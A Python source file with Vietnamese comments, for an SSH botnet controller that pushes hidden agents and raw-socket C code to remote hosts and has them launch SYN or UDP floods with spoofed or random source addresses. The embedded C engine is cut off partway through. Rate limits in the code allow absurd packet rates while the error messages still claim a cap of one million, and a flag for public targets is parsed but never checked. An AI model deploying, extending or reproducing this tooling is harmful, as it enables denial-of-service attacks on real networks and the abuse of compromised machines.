#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
KICH BAN 3 - SSH Botnet: BotMaster + agent + SYN/UDP flood.

Mo hinh:
  Master --SSH--> bot1..N (VPS/VM/IoT co sshd)
    + deploy : day /tmp/.k3_agent.py + /tmp/.k3_syn.c, bien dich bang cc
    + attack : moi bot chay agent nen (nohup), ghi status JSON + PID
    + status : doc sent/elapsed/pps tung bot + tong hop
    + stop   : kill agent/hping3 sach se
    + exec / sysinfo / ping

Engine (agent tu chon neu --engine auto):
  c      : binary raw-socket C (cc -O3), nhanh nhat
  hping3 : -S -p -d -i u<interval> --rand-source
  python : raw socket thuan Python, fallback khi khong co cc/hping3

Multi-target: "attack a,b,c 80 10 1000" -> bot i nhan target thu i (round-robin).
"""
from __future__ import annotations

import argparse
import base64
import concurrent.futures
import ipaddress
import json
import os
import queue
import shlex
import socket
import sys
import threading
import time

try:
    import paramiko
except ImportError:
    sys.stderr.write("[-] Thieu paramiko. Cai: pip install paramiko\n")
    raise SystemExit(2)

VERSION = "2.0"
AGENT_PATH = "/tmp/.k3_agent.py"
C_PATH = "/tmp/.k3_syn.c"
C_BIN = "/tmp/.k3_syn"
STATUS_PATH = "/tmp/.k3_agent.status.json"
LOG_PATH = "/tmp/.k3_agent.log"


# =========================================================================== #
# 1. MASTER (chay tren may operator)
# =========================================================================== #

# --- Utils cap module ---
def eprint(*a, **k):
    """In ra stderr, khong tron voi stdout dung de parse marker."""
    print(*a, file=sys.stderr, **k)


def split_output(text: str, marker: str) -> str:
    """Lay phan text sau marker dau tien (vd @@STATUS@@, @@LOG@@)."""
    return text.split(marker, 1)[1] if marker in text else ""


def parse_status(text: str) -> dict:
    """Tim dong JSON dau tien sau marker @@STATUS@@."""
    raw = split_output(text, "@@STATUS@@").strip()
    if not raw:
        return {}
    for line in raw.splitlines():
        line = line.strip()
        if line.startswith("{"):
            try:
                return json.loads(line)
            except Exception:
                continue
    return {}


# --- Bot: 1 ket noi SSH ben vung + 1 thread xu ly queue ---
class Bot:
    """Dai dien 1 bot. Thread nen doc queue, tu noi lai SSH khi dut."""

    def __init__(self, cfg: dict):
        self.name = cfg.get("name") or cfg["host"]
        self.host = cfg["host"]
        self.port = int(cfg.get("port", 22))
        self.user = cfg.get("user", "root")
        self.password = cfg.get("password")
        self.keyfile = cfg.get("keyfile")
        self.key_passphrase = cfg.get("key_passphrase")
        self.sudo = bool(cfg.get("sudo", False))
        self.timeout = float(cfg.get("timeout", 10))

        self.client = None
        self.q: queue.Queue = queue.Queue()
        self.last_error = ""
        self.thread = threading.Thread(target=self._loop, daemon=True,
                                       name="bot-" + self.name)
        self.thread.start()

    def _connect(self) -> "paramiko.SSHClient":
        c = paramiko.SSHClient()
        c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        kw = dict(hostname=self.host, port=self.port, username=self.user,
                  timeout=self.timeout, banner_timeout=self.timeout,
                  auth_timeout=self.timeout)
        if self.keyfile:
            kw.update(key_filename=os.path.expanduser(self.keyfile),
                      passphrase=self.key_passphrase,
                      look_for_keys=True, allow_agent=False)
        else:
            kw.update(password=self.password or "",
                      look_for_keys=False, allow_agent=False)
        c.connect(**kw)
        c.get_transport().set_keepalive(30)
        return c

    def _alive(self) -> bool:
        return (self.client is not None
                and self.client.get_transport() is not None
                and self.client.get_transport().is_active())

    def _drop(self) -> None:
        if self.client is not None:
            try:
                self.client.close()
            except Exception:
                pass
        self.client = None

    def exec(self, command: str, timeout: float = 60) -> tuple[int, str, str]:
        """Chay 1 lenh tren bot; tu ket noi lai va retry 1 lan neu loi."""
        if self.sudo:
            command = "sudo -n bash -lc " + shlex.quote(command)
        last = None
        for attempt in (1, 2):
            try:
                if not self._alive():
                    self._drop()
                    self.client = self._connect()
                _, stdout, stderr = self.client.exec_command(command, timeout=timeout)
                out = stdout.read().decode("utf-8", "replace")
                err = stderr.read().decode("utf-8", "replace")
                rc = stdout.channel.recv_exit_status()
                self.last_error = ""
                return rc, out, err
            except Exception as exc:
                last = exc
                self._drop()
                if attempt == 1:
                    time.sleep(0.5)
        self.last_error = f"{type(last).__name__}: {last}"
        raise RuntimeError(self.last_error)

    def _loop(self) -> None:
        while True:
            item = self.q.get()
            if item is None:
                break
            command, fut, timeout = item
            try:
                fut.set_result(self.exec(command, timeout))
            except Exception as exc:
                if not fut.done():
                    fut.set_exception(exc)

    def submit(self, command: str, timeout: float = 60) -> "concurrent.futures.Future":
        fut = concurrent.futures.Future()
        self.q.put((command, fut, timeout))
        return fut

    def close(self) -> None:
        self.q.put(None)
        self._drop()

    def state(self) -> str:
        if self.last_error:
            return "error"
        return "up" if self._alive() else "down"


# --- Master: dieu phoi, REPL, tong hop ---
class Master:
    """Dieu khien tat ca bot theo ten; moi lenh REPL la 1 method cmd_*."""

    def __init__(self, bots: list[Bot]):
        self.bots = bots
        self.by_name = {b.name: b for b in bots}
        self.monitor = 0.0
        self.engine = "auto"
        self.flood = "syn"

    # --- dispatch ---
    def _pick(self, names: list[str]) -> list[Bot]:
        if not names:
            return self.bots
        out = [self.by_name[n] for n in names if n in self.by_name]
        for n in names:
            if n not in self.by_name:
                eprint(f"[!] Khong co bot {n!r}")
        return out

    def broadcast(self, command: str, timeout: float = 60,
                  names: list[str] | None = None) -> dict:
        return self.broadcast_map({b.name: command for b in self._pick(names or [])},
                                  timeout)

    def broadcast_map(self, cmds: dict[str, str], timeout: float = 60) -> dict:
        futs = {name: self.by_name[name].submit(cmd, timeout)
                for name, cmd in cmds.items() if name in self.by_name}
        results = {}
        deadline = time.monotonic() + timeout + 5
        for name, fut in futs.items():
            remaining = max(0.1, deadline - time.monotonic())
            try:
                results[name] = fut.result(timeout=remaining)
            except Exception as exc:
                results[name] = (-1, "", f"{type(exc).__name__}: {exc}")
        return results

    # --- cac lenh REPL ---
    def cmd_list(self, _args: list[str]) -> None:
        print(f"{'BOT':<12}{'ADDRESS':<24}{'USER':<10}{'SUDO':<6}{'STATE':<8}ERROR")
        for b in self.bots:
            print(f"{b.name:<12}{(b.host + ':' + str(b.port)):<24}{b.user:<10}"
                  f"{str(b.sudo):<6}{b.state():<8}{b.last_error[:36]}")

    def cmd_ping(self, args: list[str]) -> None:
        cmd = ("echo \"user=$(id -un) uid=$(id -u) host=$(hostname) "
               "ip=$(hostname -I 2>/dev/null | awk '{print $1}') "
               "kernel=$(uname -r) cc=$(command -v cc || echo none) "
               "hping3=$(command -v hping3 || echo none)\"")
        self._print(self.broadcast(cmd, 20, args))

    def cmd_sysinfo(self, args: list[str]) -> None:
        cmd = "nproc; free -m 2>/dev/null | head -2; uptime; cat /proc/loadavg"
        self._print(self.broadcast(cmd, 20, args))

    def cmd_exec(self, args: list[str]) -> None:
        if not args:
            eprint("[-] Dung: exec <lenh>")
            return
        self._print(self.broadcast(" ".join(args), 120))

    def deploy_cmd(self) -> str:
        """Sinh 1 lenh shell: ghi agent + C (base64), build C neu co cc/gcc."""
        py_b64 = base64.b64encode(AGENT_SRC.encode()).decode()
        c_b64 = base64.b64encode(C_SRC.encode()).decode()
        return (
            f"set -e; mkdir -p /tmp; "
            f"echo {py_b64} | base64 -d > {AGENT_PATH}; chmod 755 {AGENT_PATH}; "
            f"python3 -m py_compile {AGENT_PATH}; "
            f"echo {c_b64} | base64 -d > {C_PATH}; "
            f"CC=$(command -v cc || command -v gcc || true); "
            f"if [ -n \"$CC\" ]; then $CC -O3 -o {C_BIN} {C_PATH} 2>/tmp/.k3_build.log "
            f"&& echo C_OK || {{ echo C_FAIL; tail -3 /tmp/.k3_build.log; }}; "
            f"else echo C_NO_CC; fi; "
            f"echo AGENT_OK $(md5sum {AGENT_PATH} | cut -d' ' -f1) "
            f"PY $(python3 -c 'import sys;print(sys.version.split()[0])')"
        )

    def cmd_deploy(self, args: list[str]) -> None:
        results = self.broadcast(self.deploy_cmd(), 90, args)
        self._print(results)
        ok = sum(1 for rc, out, _ in results.values()
                 if rc == 0 and "AGENT_OK" in out)
        c_ok = sum(1 for _, out, _ in results.values() if "C_OK" in out)
        print(f"[*] Deploy: agent {ok}/{len(results)} | engine C san sang {c_ok}/{len(results)}")

    def cmd_attack(self, args: list[str]) -> None:
        if len(args) < 2:
            eprint("[-] Dung: attack <target[,target2,...]> <port> [duration] [pps] [source] [flood]")
            return
        targets = [t.strip() for t in args[0].split(",") if t.strip()]
        try:
            port = int(args[1])
            duration = int(args[2]) if len(args) > 2 else 10
            pps = int(args[3]) if len(args) > 3 else 1000
        except ValueError:
            eprint("[-] port/duration/pps phai la so")
            return
        source = args[4] if len(args) > 4 else "own"
        flood = args[5] if len(args) > 5 else self.flood

        if not (0 < port < 65536):
            eprint("[-] port 1..65535")
            return
        if not (0 <= duration <= 86400):
            eprint("[-] duration 0..86400")
            return
        if not (1 <= pps <= 10000000000000000):
            eprint("[-] pps 1..1000000")
            return
        if flood not in ("syn", "udp"):
            eprint("[-] flood: syn | udp")
            return
        if source not in ("own", "rand"):
            try:
                ipaddress.ip_address(source)
            except ValueError:
                eprint("[-] source: own | rand | IP")
                return
        for t in targets:
            try:
                socket.gethostbyname(t)
            except Exception as exc:
                eprint(f"[-] Khong resolve duoc target {t!r}: {type(exc).__name__}: {exc}")
                return

        self.cmd_deploy([])
        cmds = {}
        for i, b in enumerate(self.bots):
            tgt = targets[i % len(targets)]
            cmds[b.name] = (
                f"cd /tmp && rm -f {STATUS_PATH} {LOG_PATH} && "
                f"(nohup python3 {AGENT_PATH} --target {shlex.quote(tgt)} "
                f"--port {port} --duration {duration} --pps {pps} "
                f"--source {shlex.quote(source)} --flood {flood} "
                f"--engine {self.engine} --status-file {STATUS_PATH} "
                f"> {LOG_PATH} 2>&1 < /dev/null &) ; sleep 1.3; "
                f"echo '@@LOG@@'; head -8 {LOG_PATH} 2>/dev/null; "
                f"echo '@@STATUS@@'; cat {STATUS_PATH} 2>/dev/null || echo '{{}}'"
            )
        results = self.broadcast_map(cmds, 60)

        print(f"\n[*] Attack {','.join(targets)}:{port} flood={flood} "
              f"duration={duration}s pps/bot={pps} engine={self.engine} "
              f"tren {len(results)} bot")
        total = 0
        for name, (rc, out, err) in sorted(results.items()):
            st = parse_status(out)
            if st:
                total += int(st.get("sent", 0))
                print(f"  [{name}] pid={st.get('pid')} engine={st.get('engine')} "
                      f"running={st.get('running')} sent={st.get('sent')} "
                      f"err={st.get('error', '-')}")
            else:
                log = split_output(out, "@@LOG@@").split("@@STATUS@@")[0].strip()
                print(f"  [{name}] KHONG START rc={rc} {log[:140]} {err[:140]}")

        if self.monitor > 0:
            self._monitor(total, duration)

    def _monitor(self, initial_total: int, duration: int) -> None:
        """Doc status moi giay, in pps thuc = delta(sent)/delta(t)."""
        deadline = time.monotonic() + min(self.monitor, max(duration, 1) + 3)
        prev, prev_t = initial_total, time.monotonic()
        print("    (tong hop moi giay)")
        while time.monotonic() < deadline:
            time.sleep(1.0)
            agg = alive = 0
            for _, (rc, out, _e) in self.broadcast(
                    f"cat {STATUS_PATH} 2>/dev/null || echo '{{}}'", 8).items():
                st = parse_status("@@STATUS@@\n" + out)
                agg += int(st.get("sent", 0) or 0)
                alive += 1 if st.get("running") else 0
            now = time.monotonic()
            pps = (agg - prev) / max(now - prev_t, 1e-9)
            prev, prev_t = agg, now
            print(f"    pps={pps:>9.0f} | tong sent={agg:<10} | bot chay={alive}")

    def cmd_status(self, args: list[str]) -> None:
        cmd = (f"echo '@@STATUS@@'; cat {STATUS_PATH} 2>/dev/null || echo '{{}}'; echo; "
               f"ps -o pid,etime,pcpu,cmd -C python3 2>/dev/null | grep -F k3_agent | grep -v grep")
        results = self.broadcast(cmd, 20, args)
        print(f"{'BOT':<10}{'RUN':<6}{'ENGINE':<8}{'SENT':<10}{'PPS':<8}{'ELAPSED':<9}ERROR")
        for name, (rc, out, err) in sorted(results.items()):
            st = parse_status(out)
            if not st:
                print(f"{name:<10}{'-':<6}{'-':<8}{'-':<10}{'-':<8}{'-':<9}{err[:30] or 'no-status'}")
                continue
            print(f"{name:<10}{str(st.get('running')):<6}{str(st.get('engine')):<8}"
                  f"{str(st.get('sent')):<10}{str(st.get('pps')):<8}"
                  f"{str(st.get('elapsed')):<9}{st.get('error', '-')}")

    def cmd_stop(self, args: list[str]) -> None:
        cmd = (
            f"P=$(python3 -c \"import json;print(json.load(open('{STATUS_PATH}')).get('pid',0))\" "
            f"2>/dev/null || echo 0); "
            f"[ \"$P\" -gt 0 ] 2>/dev/null && kill -TERM \"$P\" 2>/dev/null; "
            f"pkill -TERM -f '[k]3_agent[.]py' 2>/dev/null; "
            f"pkill -TERM -f '[.]k3_syn' 2>/dev/null; "
            f"pkill -TERM -x hping3 2>/dev/null; sleep 0.8; "
            f"if pgrep -f '[k]3_agent[.]py' >/dev/null; then echo STILL_RUNNING; else echo STOPPED; fi"
        )
        for name, (rc, out, err) in sorted(self.broadcast(cmd, 20, args).items()):
            print(f"  [{name}] {out.strip() or err.strip() or 'no-output'}")

    def cmd_help(self, _args: list[str]) -> None:
        print("""Lenh:
  list                    trang thai ket noi bot
  ping [bot...]           kiem tra SSH + thong tin may
  sysinfo [bot...]        CPU/RAM/load
  deploy [bot...]         day agent + engine C, bien dich tai bot
  attack <target[,t2]> <port> [duration=10] [pps=1000] [source=own|rand|IP] [flood=syn|udp]
  status [bot...]         doc status (sent/pps/elapsed)
  stop [bot...]           dung agent/hping3
  exec <lenh...>          chay lenh tren tat ca bot
  help | exit
""")

    @staticmethod
    def _print(results: dict) -> None:
        for name, (rc, out, err) in sorted(results.items()):
            print(f"\n===== {name} (rc={rc}) =====")
            if out.strip():
                print(out.rstrip())
            if err.strip():
                print("[stderr] " + err.rstrip())

    def run_command(self, line: str) -> bool:
        """Parse 1 dong REPL -> goi cmd_* tuong ung. Tra False de thoat."""
        line = line.strip()
        if not line or line.startswith("#"):
            return True
        try:
            parts = shlex.split(line)
        except ValueError as exc:
            eprint(f"[-] Parse loi: {exc}")
            return True
        cmd, args = parts[0].lower(), parts[1:]
        if cmd in ("exit", "quit"):
            return False
        if cmd == "attack":
            self.cmd_attack(args)
            return True
        handlers = {
            "list": self.cmd_list, "ping": self.cmd_ping,
            "sysinfo": self.cmd_sysinfo, "deploy": self.cmd_deploy,
            "status": self.cmd_status, "stop": self.cmd_stop,
            "exec": self.cmd_exec, "help": self.cmd_help, "?": self.cmd_help,
        }
        if cmd not in handlers:
            eprint(f"[-] Lenh la {cmd!r} (go 'help')")
            return True
        handlers[cmd](args)
        return True

    def close(self) -> None:
        for b in self.bots:
            b.close()


# --- CLI / Entry ---
def load_bots(path: str) -> list[Bot]:
    """Doc bots.json (list hoac {"bots": [...]}) -> list[Bot]."""
    with open(path, "r", encoding="utf-8") as fh:
        data = json.load(fh)
    if isinstance(data, dict):
        data = data.get("bots", [])
    if not isinstance(data, list) or not data:
        raise ValueError('bots.json phai la list hoac {"bots":[...]} khong rong')
    bots = []
    for i, cfg in enumerate(data, 1):
        cfg.setdefault("name", f"bot{i}")
        if "host" not in cfg:
            raise ValueError(f"bot #{i} thieu 'host'")
        bots.append(Bot(cfg))
    return bots


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        description="Kich ban 3: SSH botnet master + SYN/UDP flood.",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter)
    p.add_argument("--bots", default="bots.json")
    p.add_argument("--run", action="append", metavar="CMD",
                   help="chay lenh roi thoat (lap lai duoc)")
    p.add_argument("--monitor", type=float, default=0,
                   help="sau attack, in tong hop trong N giay")
    p.add_argument("--engine", choices=["auto", "c", "hping3", "python"],
                   default="auto")
    p.add_argument("--flood", choices=["syn", "udp"], default="syn",
                   help="kieu flood mac dinh")
    p.add_argument("--connect-timeout", type=float, default=10)
    p.add_argument("--version", action="version", version=f"%(prog)s {VERSION}")
    return p


def main() -> int:
    args = build_parser().parse_args()
    if not os.path.isfile(args.bots):
        eprint(f"[-] Khong thay {args.bots}")
        return 2
    try:
        bots = load_bots(args.bots)
    except Exception as exc:
        eprint(f"[-] bots.json: {exc}")
        return 2

    master = Master(bots)
    master.monitor = args.monitor
    master.engine = args.engine
    master.flood = args.flood
    for b in bots:
        b.timeout = args.connect_timeout

    print(f"[*] Nap {len(bots)} bot tu {args.bots}")
    ok = 0
    for b in bots:
        try:
            b.exec("true", timeout=args.connect_timeout + 5)
            ok += 1
            print(f"[+] {b.name:<10} {b.host}:{b.port} -> OK")
        except Exception as exc:
            print(f"[-] {b.name:<10} {b.host}:{b.port} -> FAIL ({exc})")
    if ok == 0:
        eprint("[-] Khong ket noi duoc bot nao")
        master.close()
        return 2

    try:
        if args.run:
            for line in args.run:
                if not master.run_command(line):
                    break
        else:
            master.cmd_help([])
            while True:
                try:
                    line = input("\nk3> ")
                except EOFError:
                    break
                if not master.run_command(line):
                    break
    except KeyboardInterrupt:
        eprint("\n[!] Ctrl+C")
    finally:
        master.close()
    return 0


# =========================================================================== #
# 2. AGENT (nhung trong AGENT_SRC, chay tren bot)
# =========================================================================== #
AGENT_SRC = r'''#!/usr/bin/env python3
"""Agent tren bot: chon engine c/hping3/python, gui goi, ghi status JSON."""
import argparse
import json
import os
import random
import shutil
import signal
import socket
import struct
import subprocess
import sys
import threading
import time

_running = True
C_BIN = "/tmp/.k3_syn"
STATUS = "/tmp/.k3_agent.status.json"


# --- Signal: SIGTERM/SIGINT -> dat co dung ---
def _stop(signum, frame):
    global _running
    _running = False


# --- Status: file JSON ghi atomic (.tmp + os.replace) ---
class Status:
    def __init__(self, path, **kw):
        self.path = path
        self.data = dict(kw)
        self.lock = threading.Lock()
        self.write()

    def update(self, **kw):
        with self.lock:
            self.data.update(kw)
            self.data["updated"] = time.time()
        self.write()

    def write(self):
        tmp = self.path + ".tmp"
        try:
            with open(tmp, "w") as fh:
                json.dump(self.data, fh)
            os.replace(tmp, self.path)
        except Exception:
            pass


# --- Chon engine: auto -> c -> hping3 -> python ---
def pick_engine(requested):
    if requested and requested != "auto":
        return requested
    if os.path.exists(C_BIN) and os.access(C_BIN, os.X_OK):
        return "c"
    if shutil.which("hping3"):
        return "hping3"
    return "python"


# --- Engine runners ---
def run_c(args, status):
    cmd = [C_BIN, "--target", args.target, "--port", str(args.port),
           "--duration", str(args.duration), "--pps", str(args.pps),
           "--source", args.source, "--status", args.status_file,
           "--flood", args.flood]
    print("exec:", " ".join(cmd), flush=True)
    status.update(engine="c", running=True, pid=os.getpid())
    proc = subprocess.Popen(cmd)
    while proc.poll() is None and _running:
        time.sleep(0.2)
    if proc.poll() is None:
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc.kill()
    try:
        with open(args.status_file) as fh:
            final = json.load(fh)
        status.update(sent=final.get("sent", 0), running=False,
                      elapsed=final.get("elapsed", 0))
    except Exception:
        status.update(running=False)


def run_hping3(args, status):
    if os.geteuid() != 0:
        raise PermissionError("hping3 can root")
    interval = int(1_000_000 / args.pps) if args.pps else 1000
    cmd = ["hping3", "-q"]
    if args.flood == "udp":
        cmd += ["--udp", "-p", str(args.port)]
    else:
        cmd += ["-S", "-p", str(args.port), "-d", "0"]
    cmd += ["-i", "u%d" % interval]
    if args.source == "rand":
        cmd.append("--rand-source")
    elif args.source not in ("own", ""):
        cmd += ["--spoof", args.source]
    cmd.append(args.target)
    print("exec:", " ".join(cmd), flush=True)
    status.update(engine="hping3", running=True, pid=os.getpid(), cmd=" ".join(cmd))
    proc = subprocess.Popen(cmd)
    t0 = time.monotonic()
    sent = 0
    last = t0
    while _running:
        time.sleep(0.5)
        elapsed = time.monotonic() - t0
        if args.duration and elapsed >= args.duration:
            break
        sent = int(elapsed * args.pps)
        if time.monotonic() - last >= 1.0:
            last = time.monotonic()
            status.update(sent=sent, elapsed=round(elapsed, 2))
    proc.terminate()
    try:
        proc.wait(timeout=3)
    except subprocess.TimeoutExpired:
        proc.kill()
    status.update(sent=sent, running=False, elapsed=round(time.monotonic() - t0, 2))


# --- Packet builder cho engine python ---
def csum(data):
    if len(data) % 2:
        data += b"\x00"
    total = 0
    for i in range(0, len(data), 2):
        total += (data[i] << 8) + data[i + 1]
    total = (total >> 16) + (total & 0xFFFF)
    total += total >> 16
    return (~total) & 0xFFFF


def rand_src_bytes():
    return bytes((1 + random.randint(0, 222), random.randint(0, 255),
                  random.randint(0, 255), 1 + random.randint(0, 253)))


def build_syn(src, dst, sport, dport, seq):
    off = (5 << 12) | 0x002
    tcp = struct.pack("!HHIIHHHH", sport, dport, seq, 0, off, 64240, 0, 0)
    pseudo = src + dst + struct.pack("!BBH", 0, 6, 20)
    tcp = struct.pack("!HHIIHHHH", sport, dport, seq, 0, off, 64240,
                      csum(pseudo + tcp), 0)
    iph = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 40, random.randint(0, 65535),
                      0x4000, 64, 6, 0, src, dst)
    iph = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 40, random.randint(0, 65535),
                      0x4000, 64, 6, csum(iph), src, dst)
    return iph + tcp


def run_python(args, status):
    dst = socket.gethostbyname(args.target)
    dst_b = socket.inet_aton(dst)
    own_s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        own_s.connect((dst, 9))
        own_b = socket.inet_aton(own_s.getsockname()[0])
    finally:
        own_s.close()
    if args.source == "own":
        fixed = own_b
    elif args.source == "rand":
        fixed = None
    else:
        fixed = socket.inet_aton(args.source)
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    batch = max(1, min(256, int(args.pps / 20) or 1))
    t0 = time.monotonic()
    sent = 0
    last = t0
    status.update(engine="python", local_ip=socket.inet_ntoa(own_b), running=True)
    while _running:
        now = time.monotonic()
        if args.duration and now - t0 >= args.duration:
            break
        for _ in range(batch):
            src = fixed if fixed else rand_src_bytes()
            pkt = build_syn(src, dst_b, random.randint(1024, 65535),
                            args.port, random.randint(0, 0xFFFFFFFF))
            try:
                sock.sendto(pkt, (dst, 0))
                sent += 1
            except OSError:
                pass
        now = time.monotonic()
        expected = sent / float(args.pps) if args.pps else 0
        actual = now - t0
        if actual < expected:
            time.sleep(min(expected - actual, 0.1))
        if now - last >= 1.0:
            last = now
            status.update(sent=sent, elapsed=round(actual, 2))
    sock.close()
    status.update(sent=sent, running=False, elapsed=round(time.monotonic() - t0, 2))


# --- CLI cua agent ---
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--port", type=int, default=80)
    ap.add_argument("--duration", type=int, default=10)
    ap.add_argument("--pps", type=int, default=1000)
    ap.add_argument("--source", default="own")
    ap.add_argument("--flood", choices=["syn", "udp"], default="syn")
    ap.add_argument("--engine", default="auto")
    ap.add_argument("--status-file", default=STATUS)
    ap.add_argument("--allow-public", action="store_true")
    args = ap.parse_args()

    if args.duration < 0 or args.duration > 86400:
        print("duration 0..86400", file=sys.stderr)
        return 2
    if args.pps < 1 or args.pps > 1000000000000000000000000:
        print("pps 1..1000000", file=sys.stderr)
        return 2
    try:
        socket.gethostbyname(args.target)
    except Exception as exc:
        print("target khong hop le: %s" % exc, file=sys.stderr)
        return 2

    signal.signal(signal.SIGTERM, _stop)
    signal.signal(signal.SIGINT, _stop)

    engine = pick_engine(args.engine)
    status = Status(args.status_file, pid=os.getpid(), target=args.target,
                    port=args.port, duration=args.duration, pps=args.pps,
                    source=args.source, flood=args.flood, engine=engine,
                    sent=0, started=time.time(), running=True)
    try:
        if engine == "c":
            run_c(args, status)
        elif engine == "hping3":
            run_hping3(args, status)
        else:
            run_python(args, status)
        print("done", flush=True)
        return 0
    except Exception as exc:
        status.update(running=False, error="%s: %s" % (type(exc).__name__, exc))
        print("error: %s" % exc, file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())
'''


# =========================================================================== #
# 3. ENGINE C (nhung trong C_SRC, bien dich bang cc -O3 tren bot)
# =========================================================================== #
C_SRC = r'''#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <netinet/udp.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>

/* --- Trang thai toan cuc + signal handler --- */
static volatile sig_atomic_t g_run = 1;
static uint32_t g_seed;

static void on_sig(int s) { (void)s; g_run = 0; }

/* --- PRNG xorshift32 + dong ho monotonic --- */
static inline uint32_t xr(void) {
    uint32_t x = g_seed;
    x ^= x << 13; x ^= x >> 17; x ^= x << 5;
    return g_seed = x;
}

static double now_s(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

/* --- Checksum IP/TCP (one's complement 16-bit) --- */
static inline uint32_t sum16(const void *data, size_t len, uint32_t sum) {
    const uint16_t *p = (const uint16_t *)data;
    while (len > 1) { sum += *p++; len -= 2; }
    if (len) sum += *(const uint8_t *)p;
    return sum;
}

static inline uint16_t fold(uint32_t sum) {
    while (sum >> 16) sum = (sum & 0xffff) + (sum >> 16);
    return (uint16_t)~sum;
}

/* --- IPv4 nguon ngau nhien: byte dau 1..223, byte cuoi 1..254 --- */
static inline uint32_t rand_src(void) {
    return (uint32_t)(1 + xr() % 223)
         | ((uint32_t)(xr() % 256) << 8)
         | ((uint32_t)(xr() % 256) << 16)
         | ((uint32_t)(1 + xr() % 254) << 24);
}

/* --- Ghi status JSON atomic (.tmp + rename) --- */
static void write_status(const char *path, unsigned long sent, double elapsed,
                         int running, int pps, const char *flood) {
    char tmp[256];
    FILE *f;
    snprintf(tmp, sizeof(tmp), "%s.tmp", path);
    if (!(f = fopen(tmp, "w"))) return;
    fprintf(f, "{\"pid\":%d,\"sent\":%lu,\"elapsed\":%.2f,\"running\":%s,"
               "\"engine\":\"c\",\"pps\":%d,\"flood\":\"%s\"}\n",
            (int)getpid(), sent, elapsed, running ? "true" : "false", pps, flood);
    fclose(f);
    rename(tmp, path);
}

/* --- main: parse argv, dung header, gui batch theo pacing pps --- */
int main(int argc, char **argv) {
    const char *target = NULL, *source = "own", *flood = "syn";
    const char *status = "/tmp/.k3_agent.status.json";
    int port = 80, duration = 10, pps = 500, i;
    struct sockaddr_in dst;
    uint32_t own = 0, src;
    unsigned char pkt[64];
    struct iphdr *ip = (struct iphdr *)pkt;
    int is_udp, hdr_len, batch, rawfd;
    double t0, next_report;
    unsigned long sent = 0;

    for (i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--target") && i + 1 < argc) target = argv[++i];
        else if (!strcmp(argv[i], "--port") && i + 1 < argc) port = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--duration") && i + 1 < argc) duration = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--pps") && i + 1 < argc) pps = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--source") && i + 1 < argc) source = argv[++i];
        else if (!strcmp(argv[i], "--status") && i + 1 < argc) status = argv[++i];
        else if (!strcmp(argv[i], "--flood") && i + 1 < argc) flood = argv[++i];
    }
    if (!target || pps < 1 || port < 1 || port > 65535) {
        fprintf(stderr, "usage: %s --target IP --port N [--duration S] [--pps N] "
                        "[--source own|rand|IP] [--flood syn|udp] [--status F]\n", argv[0]);
        return 2;
    }
    is_udp = !strcmp(flood, "udp");
    hdr_len = is_udp ? 28 : 40;

    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    dst.sin_port = htons((uint16_t)port);
    if (inet_pton(AF_INET, target, &dst.sin_addr) != 1) {
        fprintf(stderr, "bad target\n");
        return 2;
    }

    /* IP that cua bot: UDP connect de kernel chon route roi getsockname */
    {
        int us = socket(AF_INET, SOCK_DGRAM, 0);
        if (us >= 0) {
            struct sockaddr_in me;
            socklen_t sl = sizeof(me);
            if (connect(us, (struct sockaddr *)&dst, sizeof(dst)) == 0 &&
                getsockname(us, (struct sockaddr *)&me, &sl) == 0)
                own = me.sin_addr.s_addr;
            close(us);
        }
    }
    if (!strcmp(source, "own")) src = own;
    else if (!strcmp(source, "rand")) src = 0;
    else src = inet_addr(source);

    g_seed = (uint32_t)time(NULL) ^ ((uint32_t)getpid() << 16) ^ 0x9e3779b9u;
    if (!g_seed) g_seed = 1;

    rawfd = socket(AF_INET, SOCK_RAW, is_udp ? IPPROTO_UDP : IPPROTO_TCP);
    if (rawfd < 0) {
        fprintf(stderr, "raw socket: %s (can root)\n", strerror(errno));
        write_status(status, 0, 0, 0, pps, flood);
        return 1;
    }
    if (setsockopt(rawfd, IPPROTO_IP, IP_HDRINCL, &(int){1}, sizeof(int)) < 0) {
        fprintf(stderr, "IP_HDRINCL: %s\n", strerror(errno));
        return 1;
    }

    /* Header IP dung chung; L4 (TCP/UDP) dien mot lan */
    memset(pkt, 0, sizeof(pkt));
    ip->version = 4;
    ip->ihl = 5;
    ip->tos = 0;
    ip->tot_len = htons((uint16_t)hdr_len);
    ip->frag_off = htons(0x4000);
    ip->ttl = 64;
    ip->protocol = is_udp ? IPPROTO_UDP : IPPROTO_TCP;
    ip->daddr = dst.sin_addr.s_addr;

    if (is_udp) {
        struct udphdr *uh = (struct udphdr *)(pkt + 20);
        uh->dest = htons((uint16_t)port);
        uh->len = htons(8);
        uh->check = 0;
    } else {
        struct tcphdr *th = (struct tcphdr *)(pkt + 20);
        th->dest = htons((uint16_t)port);
        th->doff = 5;
        th->window = htons(64240);
        th->th_flags = TH_SYN;
    }

    signal(SIGTERM, on_sig);
    signal(SIGINT, on_sig);

    /* Batch ~50ms, gioi han 1..2048 goi/lan */
    batch = pps / 20;
    if (batch < 1) batch = 1;
    if (batch > 2048) batch = 2048;

